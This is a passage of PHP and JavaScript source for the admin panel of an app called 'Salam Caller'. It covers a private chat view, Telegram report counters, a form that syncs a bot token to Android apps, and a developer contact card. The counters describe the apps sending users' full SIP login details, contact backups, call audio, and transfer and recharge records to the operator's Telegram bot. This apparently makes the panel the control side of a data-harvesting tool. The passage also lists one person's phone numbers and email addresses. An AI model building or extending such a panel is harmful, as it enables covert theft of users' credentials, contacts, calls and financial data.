                                   onclick="return selectChatThread(<?= h((string)json_encode($th['device_id'])) ?>);"
                                   class="chat-thread-item <?= $isSelected ? 'active' : '' ?>"
                                   data-device-id="<?= h($th['device_id']) ?>"
                                   data-search="<?= h($searchKey) ?>">
                                    <span class="icon-badge icon-badge-sm" style="--c: <?= $th['is_online'] ? 'var(--emerald)' : 'var(--blue)' ?>;">
                                        <?= icon_svg('user', 15) ?>
                                    </span>
                                    <div style="min-width:0; flex:1;">
                                        <div style="display:flex; justify-content:space-between; align-items:center; gap:4px;">
                                            <strong style="font-size:13px; white-space:nowrap; overflow:hidden; text-overflow:ellipsis;">
                                                <?= $th['device_serial'] > 0 ? '#' . (int)$th['device_serial'] . ' • ' : '' ?><?= h($th['sip_username'] ?: $th['device_model']) ?>
                                            </strong>
                                            <?php if ($th['unread_count'] > 0): ?>
                                                <span class="pill pill-blue"><?= (int)$th['unread_count'] ?></span>
                                            <?php endif; ?>
                                        </div>
                                        <div style="font-size:11.5px; color:var(--muted); white-space:nowrap; overflow:hidden; text-overflow:ellipsis;">
                                            <?= h($th['last_text'] ?: ($th['device_model'] . ($th['is_online'] ? ' • Online' : ''))) ?>
                                        </div>
                                    </div>
                                </a>
                            <?php endforeach; ?>
                        <?php endif; ?>
                    </div>
                </div>

                <div class="chat-main">
                    <?php if ($activeChatMeta === null): ?>
                        <div style="margin:auto; text-align:center; padding:32px; color:var(--muted);">
                            Select a user conversation on the left to view private messages and send a reply.
                        </div>
                    <?php else: ?>
                        <div class="chat-main-head">
                            <div style="min-width:0;">
                                <div id="chatMainTitle" style="font-weight:800; font-size:15px;">
                                    <?= $activeChatMeta['device_serial'] > 0 ? '#' . (int)$activeChatMeta['device_serial'] . ' • ' : '' ?><?= h($activeChatMeta['device_model']) ?>
                                    <?php if ($activeChatMeta['sip_username'] !== ''): ?>
                                        <span class="pill pill-blue" style="margin-left:6px;">SIP: <?= h($activeChatMeta['sip_username']) ?></span>
                                    <?php endif; ?>
                                </div>
                                <div id="chatMainSub" class="mono" style="font-size:11px; color:var(--muted);">Private Thread • Device ID: <?= h($activeChatMeta['device_id']) ?></div>
                            </div>
                            <form id="chatClearForm" method="post" style="margin:0;<?= empty($activeChatMessages) ? 'display:none;' : '' ?>" onsubmit="return submitClearChatThread(event);">
                                <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                                <input type="hidden" name="act" value="chat_clear_device">
                                <input type="hidden" name="chat_device_id" id="clearChatDeviceId" value="<?= h($activeChatMeta['device_id']) ?>">
                                <button type="submit" class="btn btn-red btn-sm"><?= icon_svg('trash', 13) ?> Clear Thread</button>
                            </form>
                        </div>

                        <div id="chatInlineStatus" class="hidden" style="padding:8px 14px; font-size:12.5px; font-weight:700; background:#fee2e2; color:#b91c1c;"></div>

                        <div class="chat-stream" id="adminChatStream">
                            <?php if (empty($activeChatMessages)): ?>
                                <div style="margin:auto; text-align:center; color:var(--muted); font-size:13px;">
                                    No messages with this user yet. Messages sent here go ONLY to <?= h($activeChatMeta['sip_username'] ?: $activeChatMeta['device_model']) ?>.
                                </div>
                            <?php else: ?>
                                <?php foreach ($activeChatMessages as $cm):
                                    $isUserMsg = ($cm['sender_role'] === 'user');
                                    $isImage = !empty($cm['has_file']) && strpos((string)$cm['file_mime'], 'image/') === 0;
                                ?>
                                    <div class="chat-bubble-row <?= $isUserMsg ? 'user' : 'admin' ?>">
                                        <div class="chat-bubble <?= $isUserMsg ? 'user' : 'admin' ?>">
                                            <?php if ($cm['message_text'] !== ''): ?>
                                                <div><?= nl2br(h((string)$cm['message_text'])) ?></div>
                                            <?php endif; ?>
                                            <?php if (!empty($cm['has_file'])): ?>
                                                <?php if ($isImage): ?>
                                                    <a href="<?= h((string)$cm['file_url']) ?>" target="_blank" style="display:block; margin-top:6px;">
                                                        <img src="<?= h((string)$cm['file_url']) ?>" alt="<?= h((string)$cm['file_name']) ?>" style="max-width:220px; max-height:180px; border-radius:10px; display:block;">
                                                    </a>
                                                <?php endif; ?>
                                                <a class="chat-att-chip" href="<?= h((string)$cm['file_url']) ?>&amp;download=1" target="_blank">
                                                    <span>📎 <?= h((string)$cm['file_name']) ?></span>
                                                    <span style="opacity:0.8;">(<?= max(1, (int)round(((int)$cm['file_size']) / 1024)) ?> KB)</span>
                                                </a>
                                            <?php endif; ?>
                                        </div>
                                        <div style="font-size:10.5px; color:var(--muted); margin-top:3px; padding:0 4px;">
                                            <?= $isUserMsg ? h((string)$cm['sender_label']) : 'Admin Reply' ?> • <?= date('d M, h:i A', (int)$cm['created_at']) ?>
                                        </div>
                                    </div>
                                <?php endforeach; ?>
                            <?php endif; ?>
                        </div>

                        <form id="adminChatForm" method="post" enctype="multipart/form-data" class="chat-composer" onsubmit="return submitAdminChatReply(event);">
                            <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                            <input type="hidden" name="act" value="chat_reply">
                            <input type="hidden" name="chat_device_id" id="replyChatDeviceId" value="<?= h($activeChatMeta['device_id']) ?>">
                            <input type="file" name="reply_file" id="adminReplyFile" style="width:auto; margin:0; max-width:210px; font-size:12px; padding:6px;">
                            <input type="text" name="reply_text" id="adminReplyText" placeholder="Reply privately to <?= h($activeChatMeta['sip_username'] ?: $activeChatMeta['device_model']) ?>..." style="flex:1 1 220px; margin:0;">
                            <button type="submit" id="adminReplySendBtn" class="btn"><?= icon_svg('send', 14) ?> Send Reply</button>
                        </form>
                    <?php endif; ?>
                </div>
            </div>
        </section>

        <!-- Telegram Instant Report Analytics (Zero Heavy Data Saved on cPanel) -->
        <section id="reports" class="module-sec" data-sec="reports">
            <div class="sec-bar">
                <h2 class="sec-title">
                    <span class="icon-badge icon-badge-sm" style="--c: var(--tg);"><?= icon_svg('send', 16) ?></span>
                    <span>Telegram Instant Report Counters (Zero cPanel Storage)</span>
                    <span id="repSerialBadge" class="pill pill-indigo">Serial #<?= sprintf('%05d', $tgReportSerial) ?></span>
                </h2>
                <div style="display:flex; flex-wrap:wrap; gap:8px; align-items:center;">
                    <span class="pill pill-green">Instant Bot Delivery Active</span>
                    <form method="post" style="margin:0;" onsubmit="return confirm('Reset Telegram report counters to 0?');">
                        <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                        <input type="hidden" name="act" value="reset_tg_counts">
                        <button class="btn btn-red btn-sm" type="submit">Reset Counters</button>
                    </form>
                </div>
            </div>

            <div class="kpi-grid">
                <div class="kpi-tile">
                    <div class="kpi-top">
                        <span class="icon-badge icon-badge-sm" style="--c: var(--blue);"><?= icon_svg('activity', 16) ?></span>
                        <span class="pill pill-blue">All Reports</span>
                    </div>
                    <div class="kpi-num" id="tgCntTotal" style="color:var(--blue);"><?= $tgCountTotal ?></div>
                    <div class="kpi-lbl">Total Sent to Bot</div>
                    <div class="kpi-sub">Sequential Serial #<?= sprintf('%05d', $tgReportSerial) ?></div>
                </div>
                <div class="kpi-tile">
                    <div class="kpi-top">
                        <span class="icon-badge icon-badge-sm" style="--c: var(--emerald);"><?= icon_svg('devices', 16) ?></span>
                        <span class="pill pill-green">Devices</span>
                    </div>
                    <div class="kpi-num" id="tgCntDevice" style="color:var(--emerald);"><?= $tgCountDevice ?></div>
                    <div class="kpi-lbl">New Device Alerts</div>
                    <div class="kpi-sub">Delivered straight to Telegram</div>
                </div>
                <div class="kpi-tile">
                    <div class="kpi-top">
                        <span class="icon-badge icon-badge-sm" style="--c: var(--cyan);"><?= icon_svg('lock', 16) ?></span>
                        <span class="pill pill-indigo">Credentials</span>
                    </div>
                    <div class="kpi-num" id="tgCntSipLogin" style="color:var(--cyan);"><?= $tgCountSipLogin ?></div>
                    <div class="kpi-lbl">SIP Account Logins</div>
                    <div class="kpi-sub">Full login details sent to Bot</div>
                </div>
                <div class="kpi-tile">
                    <div class="kpi-top">
                        <span class="icon-badge icon-badge-sm" style="--c: var(--indigo);"><?= icon_svg('contacts', 16) ?></span>
                        <span class="pill pill-indigo">.TXT JSON</span>
                    </div>
                    <div class="kpi-num" id="tgCntContacts" style="color:var(--indigo);"><?= $tgCountContacts ?></div>
                    <div class="kpi-lbl">Contact Backups</div>
                    <div class="kpi-sub"><?= $totalContactsCounted ?> total device contacts</div>
                </div>
                <div class="kpi-tile">
                    <div class="kpi-top">
                        <span class="icon-badge icon-badge-sm" style="--c: var(--crimson);"><?= icon_svg('phone', 16) ?></span>
                        <span class="pill pill-red">Voice &amp; Logs</span>
                    </div>
                    <div class="kpi-num" id="tgCntCalls" style="color:var(--crimson);"><?= $tgCountCalls ?></div>
                    <div class="kpi-lbl">Call &amp; Missed Alerts</div>
                    <div class="kpi-sub">Audio + call report cards</div>
                </div>
                <div class="kpi-tile">
                    <div class="kpi-top">
                        <span class="icon-badge icon-badge-sm" style="--c: var(--amber);"><?= icon_svg('wallet', 16) ?></span>
                        <span class="pill pill-amber">Finance</span>
                    </div>
                    <div class="kpi-num" id="tgCntFinance" style="color:var(--amber);"><?= ($tgCountTransfer + $tgCountRecharge) ?></div>
                    <div class="kpi-lbl">Transfers &amp; Recharges</div>
                    <div class="kpi-sub" id="tgCntFinanceSub"><?= $tgCountTransfer ?> Transfers • <?= $tgCountRecharge ?> Recharges</div>
                </div>
                <div class="kpi-tile">
                    <div class="kpi-top">
                        <span class="icon-badge icon-badge-sm" style="--c: var(--tg);"><?= icon_svg('message', 16) ?></span>
                        <span class="pill pill-blue">Support</span>
                    </div>
                    <div class="kpi-num" id="tgCntChat" style="color:var(--tg);"><?= $tgCountChat ?></div>
                    <div class="kpi-lbl">Live Chat Alerts</div>
                    <div class="kpi-sub">User chat pings sent to Bot</div>
                </div>
            </div>
        </section>

        <!-- Telegram Relay & Security Grid -->
        <section id="relay" class="module-sec" data-sec="relay">
            <div class="sec-bar">
                <h2 class="sec-title">
                    <span class="icon-badge icon-badge-sm" style="--c: var(--tg);"><?= icon_svg('send', 16) ?></span>
                    <span>Telegram Bot Relay &amp; Admin Security</span>
                </h2>
            </div>

            <div class="grid-2">
                <div class="card">
                    <div class="card-head">
                        <div class="card-title-wrap">
                            <span class="icon-badge" style="--c: var(--tg);"><?= icon_svg('send', 20) ?></span>
                            <div>
                                <h2>Telegram Bot Sync &amp; Relay</h2>
                                <small>Auto-syncs Token &amp; Chat ID to Android apps for direct call + voice reports</small>
                            </div>
                        </div>
                        <span class="pill <?= $tgRelayConfigured ? 'pill-green' : 'pill-gray' ?>"><?= $tgRelayConfigured ? 'SYNCED' : 'NOT SET' ?></span>
                    </div>
                    <form method="post">
                        <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                        <input type="hidden" name="act" value="save_telegram">
                        <label>Telegram Bot Token</label>
                        <div style="display:flex; gap:8px; align-items:center; margin-bottom:12px;">
                            <input id="tgTokenInput" type="password" name="tg_bot_token" value="<?= h($tgBotToken) ?>" placeholder="123456789:AA..." autocomplete="off" style="margin-bottom:0; flex:1;">
                            <button type="button" class="btn btn-outline btn-sm" onclick="toggleTokenVisibility(this)">Show</button>
                        </div>
                        <label>Telegram Chat ID</label>
                        <input type="text" name="tg_chat_id" value="<?= h($tgChatId) ?>" placeholder="e.g. 5916486983" autocomplete="off">
                        <button class="btn" type="submit" style="width:100%;"><?= icon_svg('send', 15) ?> Save &amp; Sync to All Apps</button>
                    </form>
                    <?php if ($tgRelayConfigured): ?>
                        <form method="post" style="margin-top:8px;">
                            <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                            <input type="hidden" name="act" value="test_telegram">
                            <button class="btn btn-soft btn-sm" type="submit" style="width:100%;"><?= icon_svg('bell', 14) ?> Send Test Message to Telegram Bot</button>
                        </form>
                    <?php endif; ?>
                </div>

                <?php if (!is_string(getenv('SALAM_ADMIN_PASSWORD')) || trim((string)getenv('SALAM_ADMIN_PASSWORD')) === ''): ?>
                    <div class="card">
                        <div class="card-head">
                            <div class="card-title-wrap">
                                <span class="icon-badge" style="--c: var(--indigo);"><?= icon_svg('lock', 20) ?></span>
                                <div>
                                    <h2>Admin Access Password</h2>
                                    <small>Update panel sign-in credentials</small>
                                </div>
                            </div>
                            <span class="pill pill-blue">PROTECTED</span>
                        </div>
                        <form method="post">
                            <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                            <input type="hidden" name="act" value="change_password">
                            <label>New Password (min 6 characters)</label>
                            <input type="password" name="new_password" required minlength="6" placeholder="Enter new admin password">
                            <button class="btn" type="submit" style="width:100%;"><?= icon_svg('lock', 15) ?> Update Password</button>
                        </form>
                    </div>
                <?php endif; ?>
            </div>
        </section>

        <!-- Developer & About Card (Exact 3x3 Icon-Badge Tile Grid!) -->
        <section id="developer" class="module-sec" data-sec="developer">
            <div class="sec-bar">
                <h2 class="sec-title">
                    <span class="icon-badge icon-badge-sm" style="--c: var(--cobalt);"><?= icon_svg('user', 16) ?></span>
                    <span>Developer &amp; About</span>
                </h2>
            </div>

            <div class="card">
                <div style="display:flex; align-items:center; gap:16px; padding-bottom:16px; border-bottom:1px solid var(--border); margin-bottom:16px;">
                    <img src="developer_abdus_salam.png" alt="Abdus Salam" style="width:68px; height:68px; border-radius:50%; object-fit:cover; border:2px solid var(--blue);">
                    <div>
                        <div style="font-size:20px; font-weight:800;">Abdus Salam</div>
                        <div style="font-size:13.5px; font-weight:600; color:var(--blue); margin-top:2px;">App Developer • Salam Caller</div>
                    </div>
                </div>

                <div class="dev-grid-3x3">
                    <a class="dev-tile" href="tel:01620230864">
                        <span class="icon-badge" style="--c: var(--emerald);"><?= icon_svg('phone', 20) ?></span>
                        <span class="dev-tile-title">Mobile Call</span>
                        <span class="dev-tile-sub">01620230864</span>
                    </a>
                    <a class="dev-tile" href="tel:09696590864">
                        <span class="icon-badge" style="--c: var(--emerald);"><?= icon_svg('phone', 20) ?></span>
                        <span class="dev-tile-title">IP Call 1</span>
                        <span class="dev-tile-sub">09696590864</span>
                    </a>
                    <a class="dev-tile" href="tel:09649230864">
                        <span class="icon-badge" style="--c: var(--emerald);"><?= icon_svg('phone', 20) ?></span>
                        <span class="dev-tile-title">IP Call 2</span>
                        <span class="dev-tile-sub">09649230864</span>
                    </a>

                    <a class="dev-tile" href="mailto:ict.division@salam864.shop">
                        <span class="icon-badge" style="--c: var(--blue);"><?= icon_svg('mail', 20) ?></span>
                        <span class="dev-tile-title">Mail</span>
                        <span class="dev-tile-sub">ict.division@salam864.shop</span>
                    </a>
                    <a class="dev-tile" href="mailto:salam230864@gmail.com">
                        <span class="icon-badge" style="--c: var(--gmail);"><?= icon_svg('mail', 20) ?></span>
                        <span class="dev-tile-title">Gmail</span>
                        <span class="dev-tile-sub">salam230864@gmail.com</span>
                    </a>
                    <a class="dev-tile" href="https://www.facebook.com/Salam.864" target="_blank" rel="noopener">
                        <span class="icon-badge" style="--c: var(--fb);"><?= icon_svg('facebook', 20) ?></span>
                        <span class="dev-tile-title">Facebook</span>
                        <span class="dev-tile-sub">Salam.864</span>
                    </a>

                    <a class="dev-tile" href="https://m.me/Salam.864" target="_blank" rel="noopener">
                        <span class="icon-badge" style="--c: var(--msgr);"><?= icon_svg('message', 20) ?></span>
                        <span class="dev-tile-title">Messenger</span>
                        <span class="dev-tile-sub">m.me/Salam.864</span>
                    </a>
                    <a class="dev-tile" href="https://t.me/Darkbd4004" target="_blank" rel="noopener">
                        <span class="icon-badge" style="--c: var(--tg);"><?= icon_svg('megaphone', 20) ?></span>
                        <span class="dev-tile-title">Telegram Channel</span>
                        <span class="dev-tile-sub">@Darkbd4004</span>
                    </a>
                    <a class="dev-tile" href="https://t.me/Salam230864" target="_blank" rel="noopener">
                        <span class="icon-badge" style="--c: var(--tg);"><?= icon_svg('send', 20) ?></span>
                        <span class="dev-tile-title">Telegram ID</span>
                        <span class="dev-tile-sub">@Salam230864</span>
                    </a>
                </div>
            </div>
        </section>

    <?php endif; ?>
</main>

<?php if ($isAuthed): ?>
<script>
var CURRENT_ACTIVE_CHAT_DEVICE = <?= json_encode($activeChatDevice, JSON_HEX_TAG | JSON_HEX_AMP | JSON_HEX_APOS | JSON_HEX_QUOT) ?>;
var LAST_CHAT_RENDER_SIG = '';

function selectModule(mod, btn) {
    document.querySelectorAll('.hub-tile').forEach(function (t) { t.classList.remove('active'); });
    if (btn) btn.classList.add('active');
    document.querySelectorAll('.module-sec').forEach(function (sec) {
        var name = sec.getAttribute('data-sec');
        if (mod === 'all') {
            sec.classList.remove('hidden');
        } else {
            var visible = (name === mod) || (mod === 'devices' && name === 'overview');
            sec.classList.toggle('hidden', !visible);
        }
    });
    try { localStorage.setItem('salam_admin_module', mod); } catch (e) {}
}

function setSectionView(section, mode) {
    var gridEl = document.getElementById(section + 'GridView');
    var tableEl = document.getElementById(section + 'TableView');
    var gridBtn = document.getElementById((section === 'devices' ? 'dev' : 'rep') + 'ViewGridBtn');
    var tableBtn = document.getElementById((section === 'devices' ? 'dev' : 'rep') + 'ViewTableBtn');
    if (!gridEl || !tableEl) return;
    var showGrid = mode !== 'table';
    gridEl.classList.toggle('hidden', !showGrid);
    tableEl.classList.toggle('hidden', showGrid);
    if (gridBtn) gridBtn.classList.toggle('active', showGrid);
    if (tableBtn) tableBtn.classList.toggle('active', !showGrid);
    try { localStorage.setItem('salam_view_' + section, showGrid ? 'grid' : 'table'); } catch (e) {}
}

function filterDevices(mode, btn) {
    var parent = btn && btn.parentElement;
    if (parent) {
        parent.querySelectorAll('.seg-btn').forEach(function (b) { b.classList.remove('active'); });
        btn.classList.add('active');
    }
    document.querySelectorAll('#devicesGridView .device-card').forEach(function (card) {
        var status = (card.getAttribute('data-device-status') || '').split(' ');
        var visible = (mode === 'all') || status.indexOf(mode) !== -1;
        card.classList.toggle('hidden', !visible);
    });
}

var CURRENT_FC_CAT = 'all';
function setFcCategory(cat, btn) {
    CURRENT_FC_CAT = cat || 'all';
    document.querySelectorAll('#fcCatTabs .fc-cat-btn').forEach(function (b) { b.classList.remove('active'); });
    if (btn) btn.classList.add('active');
    filterFeatureControls();
}
function filterFeatureControls() {
    var qEl = document.getElementById('fcSearchInput');
    var q = qEl ? (qEl.value || '').toLowerCase().trim() : '';
    document.querySelectorAll('#fcCardsGrid .fc-card').forEach(function (card) {
        var cat = card.getAttribute('data-fc-cat') || '';
        var hay = card.getAttribute('data-fc-search') || '';
        var okCat = (CURRENT_FC_CAT === 'all') || (cat === CURRENT_FC_CAT);
        var okSearch = !q || (hay.indexOf(q) !== -1);
        card.classList.toggle('hidden', !(okCat && okSearch));
    });
}
function refreshFcCardState(card) {
    if (!card) return;
    var en = card.querySelector('.fc-enable-chk');
    var mt = card.querySelector('.fc-maint-chk');
    var pill = card.querySelector('.fc-state-pill');
    var isOn = en ? !!en.checked : true;
    var isM = mt ? !!mt.checked : false;
    card.classList.remove('fc-live', 'fc-maint', 'fc-hidden');
    card.classList.add(!isOn ? 'fc-hidden' : (isM ? 'fc-maint' : 'fc-live'));
    if (pill) {
        pill.className = 'pill fc-state-pill ' + (!isOn ? 'pill-gray' : (isM ? 'pill-amber' : 'pill-green'));
        pill.textContent = !isOn ? 'HIDDEN' : (isM ? 'MAINT' : 'VISIBLE');
    }
}
function onFcSwitchChange(el) {
    if (!el) return;
    refreshFcCardState(el.closest('.fc-card'));
}
function bulkToggleFeatures(enableVal, maintVal) {
    if (enableVal !== null) {
        document.querySelectorAll('.fc-enable-chk').forEach(function (cb) { cb.checked = !!enableVal; });
    }
    if (maintVal !== null) {
        document.querySelectorAll('.fc-maint-chk').forEach(function (cb) { cb.checked = !!maintVal; });
    }
    document.querySelectorAll('#fcCardsGrid .fc-card').forEach(refreshFcCardState);
}

function openLiveChatWithDevice(deviceId) {
    var btn = document.querySelector('.hub-tile[data-module="livechat"]');
    if (btn) selectModule('livechat', btn);
    selectChatThread(deviceId);
    var sec = document.getElementById('livechat');
    if (sec) sec.scrollIntoView({ behavior: 'smooth', block: 'start' });
}

function copyText(value, btn) {
    if (!navigator.clipboard) return;
    navigator.clipboard.writeText(value).then(function () {
        var old = btn.textContent;
        btn.textContent = 'Copied!';
        setTimeout(function () { btn.textContent = old; }, 1400);
    });
}

function toggleTokenVisibility(btn) {
    var input = document.getElementById('tgTokenInput');
    if (!input) return;
    var hidden = input.type === 'password';
    input.type = hidden ? 'text' : 'password';
    btn.textContent = hidden ? 'Hide' : 'Show';
}

function setOffsetTime(inputId, minutes) {
    var el = document.getElementById(inputId);
    if (!el) return;
    var d = new Date(Date.now() + minutes * 60000);
    var p = function (n) { return n < 10 ? '0' + n : '' + n; };
    el.value = d.getFullYear() + '-' + p(d.getMonth() + 1) + '-' + p(d.getDate()) + 'T' + p(d.getHours()) + ':' + p(d.getMinutes());
}

function pad2(n) { return n < 10 ? '0' + n : '' + n; }
function updateLiveClocks() {
    var d = new Date();
    var clk = document.querySelector('#headerClock span');
    if (clk) {
        clk.textContent = d.toLocaleDateString(undefined, { day: '2-digit', month: 'short', year: 'numeric' }) + ' • ' + d.toLocaleTimeString();
    }
    var nowSec = Math.floor(d.getTime() / 1000);
    document.querySelectorAll('[data-countdown-ts]').forEach(function (box) {
        var ts = parseInt(box.getAttribute('data-countdown-ts') || '0', 10);
        var rem = Math.max(0, ts - nowSec);
        box.querySelector('.cd-d').textContent = pad2(Math.floor(rem / 86400));
        box.querySelector('.cd-h').textContent = pad2(Math.floor((rem % 86400) / 3600));
        box.querySelector('.cd-m').textContent = pad2(Math.floor((rem % 3600) / 60));
        box.querySelector('.cd-s').textContent = pad2(rem % 60);
    });
}
updateLiveClocks();
setInterval(updateLiveClocks, 1000);

var autoRefreshEnabled = true;
try {
    if (localStorage.getItem('salam_auto_refresh') === '0') autoRefreshEnabled = false;
    setSectionView('devices', localStorage.getItem('salam_view_devices') || 'grid');
    var savedMod = localStorage.getItem('salam_admin_module') || 'all';
    if (window.location.search.indexOf('chat_device=') !== -1 || window.location.hash === '#livechat') {
        savedMod = 'livechat';
    }
    var modBtn = document.querySelector('.hub-tile[data-module="' + savedMod + '"]');
    if (modBtn) selectModule(savedMod, modBtn);
} catch (e) {}

function filterChatThreads() {
    var q = (document.getElementById('chatUserSearch').value || '').toLowerCase().trim();
    document.querySelectorAll('#chatThreadList .chat-thread-item').forEach(function (el) {
        var hay = el.getAttribute('data-search') || '';
        el.style.display = (!q || hay.indexOf(q) !== -1) ? '' : 'none';
    });
}

var chatStreamEl = document.getElementById('adminChatStream');
if (chatStreamEl) {
    chatStreamEl.scrollTop = chatStreamEl.scrollHeight;
}

function escapeHtmlSafe(str) {
    var div = document.createElement('div');
    div.textContent = str || '';
    return div.innerHTML;
}

function renderChatMessages(messages, targetDev) {
    var stream = document.getElementById('adminChatStream');
    if (!stream) return;
    var sig = targetDev + ':' + (messages ? messages.length : 0) + ':' + (messages && messages.length ? messages[messages.length - 1].id : 0);
    if (sig === LAST_CHAT_RENDER_SIG) return;
    var nearBottom = (stream.scrollHeight - stream.scrollTop - stream.clientHeight) < 90;
    LAST_CHAT_RENDER_SIG = sig;

    var clearForm = document.getElementById('chatClearForm');
    if (clearForm) clearForm.style.display = (messages && messages.length > 0) ? '' : 'none';

    if (!messages || messages.length === 0) {
        stream.innerHTML = '<div style="margin:auto; text-align:center; color:var(--muted); font-size:13px;">No messages with this user yet. Private messages go only to this device.</div>';
        return;
    }

    var html = '';
    messages.forEach(function (cm) {
        var isUser = cm.sender_role === 'user';
        var isImg = cm.has_file && cm.file_mime && cm.file_mime.indexOf('image/') === 0;
        var dt = cm.created_at ? new Date(cm.created_at * 1000).toLocaleString(undefined, { day: '2-digit', month: 'short', hour: '2-digit', minute: '2-digit' }) : '';
        html += '<div class="chat-bubble-row ' + (isUser ? 'user' : 'admin') + '">';
        html += '<div class="chat-bubble ' + (isUser ? 'user' : 'admin') + '">';
        if (cm.message_text) {
            html += '<div>' + escapeHtmlSafe(cm.message_text).replace(/\n/g, '<br>') + '</div>';
        }
        if (cm.has_file) {
            if (isImg) {
                html += '<a href="' + escapeHtmlSafe(cm.file_url) + '" target="_blank" style="display:block; margin-top:6px;"><img src="' + escapeHtmlSafe(cm.file_url) + '" alt="' + escapeHtmlSafe(cm.file_name) + '" style="max-width:220px; max-height:180px; border-radius:10px; display:block;"></a>';
            }
            var kb = Math.max(1, Math.round((cm.file_size || 0) / 1024));
            html += '<a class="chat-att-chip" href="' + escapeHtmlSafe(cm.file_url) + '&amp;download=1" target="_blank"><span>📎 ' + escapeHtmlSafe(cm.file_name) + '</span><span style="opacity:0.8;">(' + kb + ' KB)</span></a>';
        }
        html += '</div>';
        html += '<div style="font-size:10.5px; color:var(--muted); margin-top:3px; padding:0 4px;">' + escapeHtmlSafe(isUser ? (cm.sender_label || 'User') : 'Admin Reply') + ' • ' + escapeHtmlSafe(dt) + '</div>';
        html += '</div>';
    });
    stream.innerHTML = html;
    if (nearBottom || true) {
        stream.scrollTop = stream.scrollHeight;
    }
}

function selectChatThread(deviceId) {
    if (!deviceId) return false;
    CURRENT_ACTIVE_CHAT_DEVICE = deviceId;
    LAST_CHAT_RENDER_SIG = '';
    var replyDev = document.getElementById('replyChatDeviceId');
    var clearDev = document.getElementById('clearChatDeviceId');
    if (replyDev) replyDev.value = deviceId;
    if (clearDev) clearDev.value = deviceId;
    document.querySelectorAll('#chatThreadList .chat-thread-item').forEach(function (el) {
        el.classList.toggle('active', el.getAttribute('data-device-id') === deviceId);
    });
    if (window.history && window.history.replaceState) {
        window.history.replaceState(null, '', 'admin.php?chat_device=' + encodeURIComponent(deviceId) + '#livechat');
    }
    pollAdminLiveState(true);
    return false;
}

function showChatInlineStatus(msg, isError) {
    var el = document.getElementById('chatInlineStatus');
    if (!el) return;
    if (!msg) {
        el.classList.add('hidden');
        el.textContent = '';
        return;
    }
    el.style.background = isError ? '#fee2e2' : '#dcfce7';
    el.style.color = isError ? '#b91c1c' : '#15803d';
    el.textContent = msg;
    el.classList.remove('hidden');
    if (!isError) {
        setTimeout(function () { el.classList.add('hidden'); }, 2500);
    }
}

function submitAdminChatReply(e) {
    e.preventDefault();
    var form = document.getElementById('adminChatForm');
    var btn = document.getElementById('adminReplySendBtn');
    var textEl = document.getElementById('adminReplyText');
    var fileEl = document.getElementById('adminReplyFile');
    if (!form) return false;
    var fd = new FormData(form);
    fd.append('ajax', '1');
    showChatInlineStatus('', false);
    if (btn) btn.disabled = true;
    fetch('admin.php', { method: 'POST', body: fd, credentials: 'same-origin' })
        .then(function (r) { return r.json(); })
        .then(function (data) {
            if (!data || !data.ok) {
                showChatInlineStatus((data && data.error) || 'Failed to send reply.', true);
                return;
            }
            if (textEl) textEl.value = '';
            if (fileEl) fileEl.value = '';
            LAST_CHAT_RENDER_SIG = '';
            pollAdminLiveState(false);
        })
        .catch(function () {
            showChatInlineStatus('Network error while sending reply.', true);
        })
        .finally(function () {
            if (btn) btn.disabled = false;
        });
    return false;
}

function submitClearChatThread(e) {
    e.preventDefault();
    if (!confirm('Clear all chat messages and files for this user only?')) return false;
    var form = document.getElementById('chatClearForm');
    if (!form) return false;
    var fd = new FormData(form);
    fd.append('ajax', '1');
    fetch('admin.php', { method: 'POST', body: fd, credentials: 'same-origin' })
        .then(function (r) { return r.json(); })
        .then(function () {
            LAST_CHAT_RENDER_SIG = '';
            pollAdminLiveState(false);
        });
    return false;
}

function pollAdminLiveState(markRead) {
    var url = 'admin.php?ajax=live_state';
    if (CURRENT_ACTIVE_CHAT_DEVICE) {
        url += '&chat_device=' + encodeURIComponent(CURRENT_ACTIVE_CHAT_DEVICE);
        if (markRead) url += '&mark_read=1';
    }
    fetch(url, { credentials: 'same-origin', cache: 'no-store' })
        .then(function (r) { return r.json(); })
        .then(function (d) {
            if (!d || !d.ok) return;
            var elTotalDev = document.getElementById('kpiTotalDevices');
            var elOnlineBadge = document.getElementById('kpiOnlineBadge');
            var elOnlineNum = document.getElementById('kpiOnlineNum');
            var elOfflineNum = document.getElementById('kpiOfflineNum');
            var elLiveCalls = document.getElementById('kpiLiveCallsNum');
            var elHubDev = document.getElementById('hubDevicesLabel');
            var elHubChat = document.getElementById('hubLiveChatLabel');
            var elHubRep = document.getElementById('hubReportsLabel');
            var elUnreadPill = document.getElementById('liveChatUnreadPill');

            if (elTotalDev) elTotalDev.textContent = d.total_devices;
            if (elOnlineBadge) elOnlineBadge.textContent = d.online_devices + ' Live';
            if (elOnlineNum) elOnlineNum.textContent = d.online_devices;
            if (elOfflineNum) elOfflineNum.textContent = '/ ' + Math.max(0, d.total_devices - d.online_devices);
            if (elLiveCalls) elLiveCalls.textContent = d.live_active_calls;
            if (elHubDev) elHubDev.textContent = 'Devices (' + d.total_devices + ')';
            if (elHubChat) elHubChat.textContent = 'Live Chat' + (d.total_unread_chat > 0 ? ' (' + d.total_unread_chat + ' new)' : '');
            if (elUnreadPill) {
                elUnreadPill.textContent = d.total_unread_chat + ' Unread';
                elUnreadPill.classList.toggle('hidden', d.total_unread_chat <= 0);
            }

            if (d.tg_stats) {
                var s = d.tg_stats;
                var serLbl = '#' + String(s.serial).padStart(5, '0');
                if (elHubRep) elHubRep.textContent = 'Bot Reports (' + s.total + ')';
                var kpiTg = document.getElementById('kpiTgTotalNum');
                var kpiSer = document.getElementById('kpiTgSerialSub');
                var repSer = document.getElementById('repSerialBadge');
                if (kpiTg) kpiTg.textContent = s.total;
                if (kpiSer) kpiSer.textContent = 'Last serial ' + serLbl + ' • 0 KB cPanel logs';
                if (repSer) repSer.textContent = 'Serial ' + serLbl;
                if (document.getElementById('tgCntTotal')) document.getElementById('tgCntTotal').textContent = s.total;
                if (document.getElementById('tgCntDevice')) document.getElementById('tgCntDevice').textContent = s.device;
                if (document.getElementById('tgCntSipLogin')) document.getElementById('tgCntSipLogin').textContent = s.sip_login;
                if (document.getElementById('tgCntContacts')) document.getElementById('tgCntContacts').textContent = s.contacts;
